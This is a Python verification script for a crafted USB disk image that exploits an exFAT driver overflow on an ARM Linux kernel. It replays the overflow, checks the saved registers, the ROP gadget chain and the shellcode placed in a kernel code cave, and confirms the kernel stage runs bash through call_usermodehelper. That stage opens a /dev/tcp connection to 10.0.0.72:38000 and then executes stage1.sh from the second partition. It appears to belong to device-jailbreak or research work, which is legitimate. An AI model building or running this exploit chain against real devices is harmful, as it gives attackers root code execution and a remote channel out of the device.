#!/usr/bin/env python3
"""Verify a built trigger image against the driver's actual copy loop and the
kernel's actual bytes.  Independent of the builder's own bookkeeping.

    verify_trigger.py <nikem-usb.img> [uImage]

Exit 0 only if every check passes.  Stdlib only (capstone is used for the stage
listing when present).

What this checks, and where each fact comes from:

  disk layout      MBR partition table, read from the image
  exFAT structure  boot region, checksums, root directory, both file sets --
                   parsed here from the on-disk fields
  the overflow     replayed exactly as exfat_core.ko does it (see replay()):
                   n-1 elements, each into its own 30-byte slot, a NUL unit is
                   stored and ends its element, a full element gets a NUL at
                   the slot end, a non-0xC1 entry ends the loop
  the frames       saved registers and the `ldm ip` frame as replayed, with the
                   gadget addresses compared to the kernel image itself
  the cave copy    memcpy replayed into a copy of the kernel's cave, every
                   frame read back from where the chain will read it
  the stage        decoded, literals compared to the kernel export table

The one thing it cannot check is where `ffsReadDir`'s caller puts the
`dir_entry_t` (the 1420 figure); see INJECTION_OFFSET below.
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from kernelimage import (  # noqa: E402
    OP_ADD, OP_SUB, KernelImage, dp_imm, exported_symbols, ldm, mov,
)

INJECTION_OFFSET = 1420   # write-up: ip = uniname + 1420 on ffsReadDir's success path
CAVE = (0xC0008358, 0xC0009000)
NUM_EXT = 67
MB = 1 << 20

results = []


def check(ok, label, detail=""):
    results.append((bool(ok), label, detail))
    print(f"  {'ok  ' if ok else 'FAIL'} {label}{': ' + detail if detail else ''}")
    return bool(ok)


def u16(b, o):
    return struct.unpack_from("<H", b, o)[0]


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def u64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def rot_add32(chk, byte):
    """The driver's byte checksum (boot region and up-case table)."""
    return ((0x80000000 if chk & 1 else 0) + (chk >> 1) + byte) & 0xFFFFFFFF


def rot_add16(chk, byte):
    """calc_checksum_2byte: rotate right one, add byte.  Used for both the
    entry-set checksum and the name hash."""
    return ((((chk & 1) << 15) | ((chk & 0xFFFE) >> 1)) + byte) & 0xFFFF


# ---- disk image -----------------------------------------------------------------

def read_partitions(img):
    check(u16(img, 510) == 0xAA55, "MBR signature")
    parts = []
    for index in range(4):
        at = 446 + 16 * index
        boot, ptype, lba, size = img[at], img[at + 4], u32(img, at + 8), u32(img, at + 12)
        parts.append((boot, ptype, lba, size))
    return parts


# ---- exFAT ----------------------------------------------------------------------

def parse_exfat(p1):
    """Returns a dict of the volume's parameters, checking what it reads."""
    vol = {}
    check(p1[0:3] == b"\xeb\x76\x90" and p1[3:11] == b"EXFAT   ", "exFAT boot sector jump and OEM")
    check(all(u16(p1, i * 512 + 510) == 0xAA55 for i in range(10)), "boot region signatures (sectors 0-9)")
    check(all(u16(p1, (12 + i) * 512 + 510) == 0xAA55 for i in range(10)), "backup boot signatures (sectors 12-21)")
    vol["sector_shift"] = p1[108]
    vol["spc_shift"] = p1[109]
    check(vol["sector_shift"] == 9, "bytes-per-sector shift is 9", str(vol["sector_shift"]))
    check(p1[110] == 1, "one FAT")
    vol["sector"] = 1 << vol["sector_shift"]
    vol["fat_off"] = u32(p1, 80)
    vol["fat_len"] = u32(p1, 84)
    vol["heap_off"] = u32(p1, 88)
    vol["clu_count"] = u32(p1, 92)
    vol["root_clu"] = u32(p1, 96)
    vol["spc"] = 1 << vol["spc_shift"]

    chk = 0
    for i, b in enumerate(p1[:11 * 512]):
        if i in (106, 107, 112):
            continue
        chk = rot_add32(chk, b)
    stored = u32(p1, 11 * 512)
    check(stored == chk and p1[11 * 512:12 * 512] == struct.pack("<I", chk) * 128,
          "boot region checksum", f"stored 0x{stored:08x} computed 0x{chk:08x}")
    check(p1[12 * 512:24 * 512] == p1[0:12 * 512], "backup boot region equals primary")

    vol["total_sectors"] = u64(p1, 72)
    check(vol["total_sectors"] * vol["sector"] == len(p1), "volume length matches partition",
          f"{vol['total_sectors'] * vol['sector']} vs {len(p1)}")
    return vol


def fat(p1, vol, clu):
    return u32(p1, vol["fat_off"] * vol["sector"] + clu * 4)


def cluster(p1, vol, clu):
    at = (vol["heap_off"] + (clu - 2) * vol["spc"]) * vol["sector"]
    return p1[at:at + vol["spc"] * vol["sector"]]


def chain(p1, vol, first):
    out, c = [], first
    while c != 0xFFFFFFFF and len(out) < 64:
        out.append(c)
        c = fat(p1, vol, c)
    return b"".join(cluster(p1, vol, c) for c in out)


def upcase_chain_checksum(p1, vol, first, length):
    data, c = b"", first
    while len(data) < length:
        data += cluster(p1, vol, c)
        c += 1                      # written contiguously by the builder
    chk = 0
    for b in data[:length]:
        chk = rot_add32(chk, b)
    return chk


# ---- the driver loop, from exfat_core.ko ------------------------------------------
# 0x1bc4 exfat_get_uni_name_from_ext_entry:
#   r5 = uniname + 30*(n-1);  each element: r3 = r4 (slot start); r4 += 30 (slot end);
#   per unit: ldrh; strh (a NUL is stored); beq out on NUL; else until r3 == r4,
#   then strh NUL at [r4] (the next slot's first unit).  Before each element the
#   entry type must be 0xC1 (exfat_get_entry_type == 0x202) or the loop bails.

def replay(names, num_ext, span=2400):
    """Returns (buffer, written mask, iterations run, stop reason)."""
    buf = bytearray(span)
    written = bytearray(span)
    cursor_slot = 0
    iterations = 0
    reason = "completed"
    for i in range(num_ext - 1):
        entry = names[i]
        if entry[0] != 0xC1:
            reason = f"iteration {i}: entry type 0x{entry[0]:02x} != 0xC1, loop bails"
            break
        for j in range(15):
            v = u16(entry, 2 + 2 * j)
            at = cursor_slot + 2 * j
            struct.pack_into("<H", buf, at, v)
            written[at] = written[at + 1] = 1
            if v == 0:
                break
        else:
            struct.pack_into("<H", buf, cursor_slot + 30, 0)
            written[cursor_slot + 30] = written[cursor_slot + 31] = 1
        cursor_slot += 30
        iterations += 1
    return buf, written, iterations, reason


def word(buf, off):
    return u32(buf, off)


def fully(written, off, n=4):
    return all(written[off:off + n])


# ---- main --------------------------------------------------------------------------

def main(argv):
    if len(argv) < 2:
        print(__doc__)
        return 2
    kernel_path = argv[2] if len(argv) > 2 else os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "..", "backups", "artifacts", "uImage-2743.bin")
    with open(argv[1], "rb") as handle:
        img = handle.read()
    kimg = KernelImage(kernel_path)
    kernel = kimg.data
    syms = exported_symbols(kimg)

    print("=== disk layout ===")
    parts = read_partitions(img)
    (b1, t1, lba1, sz1), (b2, t2, lba2, sz2) = parts[0], parts[1]
    check(b1 == 0x80 and t1 == 0x07 and lba1 == 2048 and sz1 == 16384,
          "partition 1: bootable exFAT (type 07) at LBA 2048, 8 MiB",
          f"boot={b1:#x} type={t1:#x} lba={lba1} sectors={sz1}")
    check(b2 == 0x00 and t2 == 0x0E and lba2 == 18432 and sz2 == 131072,
          "partition 2: FAT16 LBA-mapped (type 0E) at LBA 18432, 64 MiB",
          f"boot={b2:#x} type={t2:#x} lba={lba2} sectors={sz2}")
    check(all(p == (0, 0, 0, 0) for p in parts[2:]), "no partition 3 or 4")
    p1 = img[lba1 * 512:(lba1 + sz1) * 512]
    p2 = img[lba2 * 512:(lba2 + sz2) * 512]

    print("\n=== partition 1: exFAT structure ===")
    vol = parse_exfat(p1)
    check(vol["root_clu"] == 2, "root directory starts at cluster 2", str(vol["root_clu"]))
    root = chain(p1, vol, vol["root_clu"])
    n_slots = len(root) // 32
    check(n_slots >= 74, "root directory holds the crafted file set", f"{n_slots} slots")

    def slot(i):
        return root[i * 32:(i + 1) * 32]

    check(slot(0)[0] == 0x83 and slot(1)[0] == 0x81 and slot(2)[0] == 0x82,
          "slots 0-2: volume label, allocation bitmap, up-case table",
          " ".join(f"{slot(i)[0]:02x}" for i in range(3)))
    upcase_first, upcase_len = u32(slot(2), 20), u64(slot(2), 24)
    check(u32(slot(2), 4) == upcase_chain_checksum(p1, vol, upcase_first, upcase_len),
          "up-case table checksum")

    def set_checksum(entries):
        chk = 0
        for i, b in enumerate(entries):
            if i < 32 and i in (2, 3):
                continue
            chk = rot_add16(chk, b)
        return chk

    probe = slot(3) + slot(4) + slot(5)
    check(slot(3)[0] == 0x85 and slot(3)[1] == 2 and slot(4)[0] == 0xC0 and slot(5)[0] == 0xC1
          and u16(probe, 2) == set_checksum(probe), "slots 3-5: PROBE.PNG file set, checksum valid",
          f"name {slot(5)[2:2 + 2 * slot(4)[3]].decode('utf-16-le')!r}")

    fb, sb = slot(6), slot(7)
    check(fb[0] == 0x85 and fb[1] == NUM_EXT and sb[0] == 0xC0, "slot 6: crafted file (0x85), num_ext, stream (0xC0)",
          f"num_ext={fb[1]}")
    names = [slot(8 + i) for i in range(NUM_EXT - 1)]
    check(all(n[0] == 0xC1 for n in names) and slot(8 + NUM_EXT - 1)[:1] == b"\x00",
          f"slots 8-{7 + NUM_EXT}: {NUM_EXT - 1} name entries (0xC1), then end of directory")
    crafted = fb + sb + b"".join(names)
    check(u16(crafted, 2) == set_checksum(crafted), "crafted file set checksum")

    payload = b"".join(n[2:32] for n in names)
    name_len, name_hash = sb[3], u16(sb, 4)
    computed_hash = 0
    for b in payload[:2 * name_len]:
        computed_hash = rot_add16(computed_hash, b)
    check(name_len == 255 and name_hash == computed_hash,
          "stream entry names the first 255 units: name_len and name hash",
          f"len={name_len} hash=0x{name_hash:04x} computed=0x{computed_hash:04x}")
    check(all(u16(payload, i) for i in range(0, 2 * name_len, 2)),
          "no NUL unit in the first 255 units (the driver's name conversion reads exactly those)")

    print("\n=== the overflow, replayed as exfat_core.ko does it ===")
    buf, written, iterations, reason = replay(names, NUM_EXT)
    check(reason == "completed" and iterations == NUM_EXT - 1,
          f"{NUM_EXT - 1} elements copied", reason)
    span = 30 * (NUM_EXT - 1)
    check(span == 1980, "span is 1980 bytes", str(span))

    print("\n=== ffsReadDir's saved registers, as they will be popped ===")
    saved = {520: "r4", 524: "r5", 528: "r6", 532: "r7", 536: "r8", 540: "r9",
             544: "sl", 548: "fp", 552: "sp", 556: "pc"}
    for off, reg in saved.items():
        check(fully(written, off), f"+{off} saved {reg} fully written", f"0x{word(buf, off):08x}")
    writeup = {520: 0x81058104, 524: 0x81078106, 528: 0xC00083D8, 532: 0x810B810A,
               536: 0x810D810C, 540: 0x810F810E, 544: 0x81118110, 548: 0xC0008428,
               552: 0xC0008E00, 556: 0xC05455BC}
    check(all(word(buf, o) == v for o, v in writeup.items()),
          "every saved register equals the value USB-EXPLOIT.md 5.1 recorded",
          " ".join(f"{saved[o]}=0x{word(buf, o):08x}" for o in sorted(saved)))
    DEST, CAVE_BASE, FAKE_SP, LDM_PC = word(buf, 528), word(buf, 548) - 40, word(buf, 552), word(buf, 556)
    GADGET = 0xE89CE79C      # ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}
    check(kimg.word(LDM_PC) == GADGET and kimg.find(struct.pack("<I", GADGET)) == [LDM_PC],
          "saved pc is the ldm ip gadget, the only such word in the kernel", f"0x{LDM_PC:08x}")

    print("\n=== the ldm ip frame at uniname + %d ===" % INJECTION_OFFSET)
    off = INJECTION_OFFSET
    frame = {off: "r2", off + 4: "r3", off + 8: "r4", off + 20: "r9", off + 24: "sl",
             off + 28: "sp", off + 32: "lr", off + 36: "pc"}
    for o, reg in frame.items():
        check(fully(written, o), f"+{o} {reg} fully written", f"0x{word(buf, o):08x}")
    check(not fully(written, off + 12) and not fully(written, off + 16),
          "+1432/+1436 r7, r8 left unwritten by the NUL unit (unused by the chain)")
    r3, r4, pc = word(buf, off + 4), word(buf, off + 8), word(buf, off + 36)
    check(r3 == syms["memcpy"], "frame r3 is memcpy", f"0x{r3:08x} = export table")
    check(r4 % 4 == 0 and 0 < r4 <= span - off, "frame r4 (copy length) fits in what was written",
          f"0x{r4:x}, stream has {span - off} bytes after the frame")
    check(word(buf, off + 28) == FAKE_SP and pc == 0xC010F424, "frame sp = FAKE_SP, pc = the copy window",
          f"sp=0x{word(buf, off + 28):08x} pc=0x{pc:08x}")
    check(kimg.words(0xC010F424, 4) == [0xE1A02004, 0xE1A0100C, 0xE1A00006, 0xE12FFF33],
          "copy window: mov r2,r4 ; mov r1,ip ; mov r0,r6 ; blx r3")
    check(all(written[o] for o in range(off, off + r4) if not off + 12 <= o < off + 20),
          "every byte memcpy will copy was written by the overflow (except r7/r8)")
    zeros = [i for i in range(0, r4, 2) if written[off + i] and written[off + i + 1]
             and u16(buf, off + i) == 0]
    check(zeros == [10], "the only NUL unit written into the copied blob is r4's high half",
          str(zeros))
    check(r4 <= span - off and off + r4 <= span, "copy length fits inside the 1980-byte span",
          f"r4=0x{r4:x}, {span - off} bytes available after the frame")

    print("\n=== the cave copy, replayed into the kernel's own bytes ===")
    cave = bytearray(kernel[KernelImage.offset(CAVE[0]):KernelImage.offset(CAVE[1])])

    def at(addr):
        return addr - CAVE[0]

    check(CAVE[0] <= DEST and DEST + r4 <= CAVE[1], "copy lands inside the cave",
          f"0x{DEST:08x}..0x{DEST + r4:08x} in 0x{CAVE[0]:08x}..0x{CAVE[1]:08x}")
    check(not any(cave), "cave is zero in the image (nothing live is overwritten)")
    check(CAVE[0] <= FAKE_SP - 32 and FAKE_SP < CAVE[1], "FAKE_SP inside the cave")
    cave[at(DEST):at(DEST + r4)] = buf[off:off + r4]          # memcpy(DEST, ip, r4)

    def pop_frame(addr, regs):
        vals = []
        for i in range(len(regs)):
            vals.append(u32(cave, at(addr) + 4 * i))
        return dict(zip(regs, vals))

    sp = word(buf, 548) - 0x28                                 # copy-window epilogue: sub sp, fp, #0x28
    check(sp == DEST + 40, "copy-window epilogue pops from where blob+40 landed", f"sp=0x{sp:08x}")
    f1 = pop_frame(sp, ["r4", "r5", "r6", "r7", "r8", "r9", "sl", "fp", "sp", "pc"])
    SAVE_IP = f1["r4"] + 0x18
    check(CAVE[0] <= SAVE_IP < CAVE[1] and f1["pc"] == 0xC04B35D0 and f1["sp"] == FAKE_SP,
          "frame 1: r4 = SAVE_IP-0x18, pc = the post-copy saver",
          f"SAVE_IP=0x{SAVE_IP:08x} pc=0x{f1['pc']:08x}")
    check(kimg.words(0xC04B35D0, 3) == [0xE5841018, 0xE24BD01C, 0xE89DA8F0],
          "saver: str r1,[r4,#0x18] ; sub sp,fp,#0x1c ; ldm sp,{r4-r7,fp,sp,pc}")

    sp = f1["fp"] - 0x1C
    f2 = pop_frame(sp, ["r4", "r5", "r6", "r7", "fp", "sp", "pc"])
    STAGE0 = f2["r4"]
    check(sp == DEST + 80 and f2["pc"] == 0xC00128EC and f2["sp"] == FAKE_SP,
          "frame 2 pops from blob+80: pc = the flush wrapper",
          f"sp=0x{sp:08x} pc=0x{f2['pc']:08x}")
    check(kimg.words(0xC00128EC, 6) == [dp_imm(OP_ADD, 1, 4, 0x1C), mov(0, 4), 0xEB002BC3,
                                        mov(0, 5), dp_imm(OP_SUB, 13, 11, 0x14), ldm([4, 5, 11, 13, 15])],
          "flush wrapper: add r1,r4,#0x1c ; mov r0,r4 ; bl v7_coherent_kern_range ; mov r0,r5 ; "
          "sub sp,fp,#0x14 ; ldm sp,{r4,r5,fp,sp,pc}")

    sp = f2["fp"] - 0x14
    f3 = pop_frame(sp, ["r4", "r5", "fp", "sp", "pc"])
    FULL, full_end = f3["r4"], f3["r5"]
    check(sp == DEST + 132 and f3["pc"] == STAGE0 and STAGE0 == DEST + 108 and FULL == DEST + 152,
          "frame 3 pops from blob+132: pc = STAGE0 at blob+108; FULL at blob+152",
          f"STAGE0=0x{STAGE0:08x} FULL=0x{FULL:08x}")
    stage0 = bytes(cave[at(STAGE0):at(STAGE0) + 24])
    # stage-0 is five instructions (20 bytes) followed by its own literal, which
    # `ldr r3,[pc,#4]` at STAGE0+8 reads from STAGE0+20.
    check(stage0[:20] == struct.pack("<5I", mov(0, 4), mov(1, 5), 0xE59F3004, 0xE12FFF33, mov(15, 4))
          and u32(stage0, 20) == syms["v7_coherent_kern_range"],
          "stage-0: mov r0,r4 ; mov r1,r5 ; ldr r3,[pc,#4] ; blx r3 ; mov pc,r4 ; v7_coherent_kern_range",
          f"literal 0x{u32(stage0, 20):08x}")
    check(FULL < full_end <= DEST + r4 and CAVE[0] <= FULL and full_end <= CAVE[1],
          "stage range FULL..full_end inside the copy and the cave",
          f"0x{FULL:08x}..0x{full_end:08x}")
    check(full_end == FULL + (r4 - 152), "full_end = FULL + stage length")

    print("\n=== the kernel stage ===")
    stage = bytes(cave[at(FULL):at(full_end)])
    check(all(u16(stage, i) for i in range(0, len(stage), 2)), "stage has no NUL unit")
    check(b"/bin/bash\x00-c\x00" in stage, 'stage carries "/bin/bash" and "-c"')
    cmd_at = stage.index(b"/bin/bash\x00-c\x00") + len(b"/bin/bash\x00-c\x00")
    command = stage[cmd_at:stage.index(b"\x00", cmd_at)].decode()
    check(command.startswith("exec 9<>/dev/tcp/10.0.0.72/38000;echo KERNEL-STAGE-OK >&9;"),
          "stage command opens the beacon first (bash /dev/tcp/HOST/PORT)", command[:62] + "...")
    check("/bin/cat $S|/bin/bash -s" in command, "stage command then runs stage1.sh from p2")
    # the stage ends with its literal pool: coherent, call_usermodehelper, park, SAVE_IP
    tail = struct.pack("<4I", syms["v7_coherent_kern_range"], syms["call_usermodehelper"],
                       syms["schedule_timeout_uninterruptible"], 0xC0008D00)
    check(stage[-16:] == tail, "stage literal pool = v7_coherent_kern_range, call_usermodehelper, "
          "schedule_timeout_uninterruptible, SAVE_IP", " ".join(f"{u32(stage, len(stage) - 16 + 4 * i):08x}"
                                                               for i in range(4)))
    pool = [u32(stage, i) for i in range(len(stage) - 16, len(stage), 4)]
    check(0xC01DE028 not in pool and 0xE3A00002 not in pool and 0xE12FFF1E not in pool,
          "no UEP patch in this stage (plain nikem profile)", str([hex(x) for x in pool]))
    try:
        from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM
    except ImportError:
        print("    (capstone not available; listing skipped)")
    else:
        print("    --- stage, first instructions (executes at 0x%08x) ---" % FULL)
        for ins in list(Cs(CS_ARCH_ARM, CS_MODE_ARM).disasm(stage, FULL))[:14]:
            print(f"    0x{ins.address:08x}  {ins.bytes.hex()}  {ins.mnemonic:8s} {ins.op_str}")

    print("\n=== partition 2 ===")
    root_entries = u16(p2, 17)
    boot_ok = p2[510:512] == b"\x55\xaa" and u16(p2, 11) == 512
    if root_entries == 0:                    # no fixed root dir: the BPB is FAT32
        boot_ok = boot_ok and p2[82:90] == b"FAT32   "
        kind = "FAT32 (mformat -F; the builder's comments say FAT16)"
    else:
        kind = "FAT16"
    check(boot_ok, f"partition 2 boot sector: {kind}", f"OEM {p2[3:11]!r}")
    check(b"STAGE1  SH " in p2 or b"STAGE1  SH" in p2[:0x100000], "stage1.sh is in the root directory")

    print("\n=== %s ===" % ("IMAGE VERIFIED" if all(r[0] for r in results) else "FAILURES ABOVE"))
    print(f"({sum(1 for r in results if r[0])}/{len(results)} checks passed)")
    return 0 if all(r[0] for r in results) else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv))
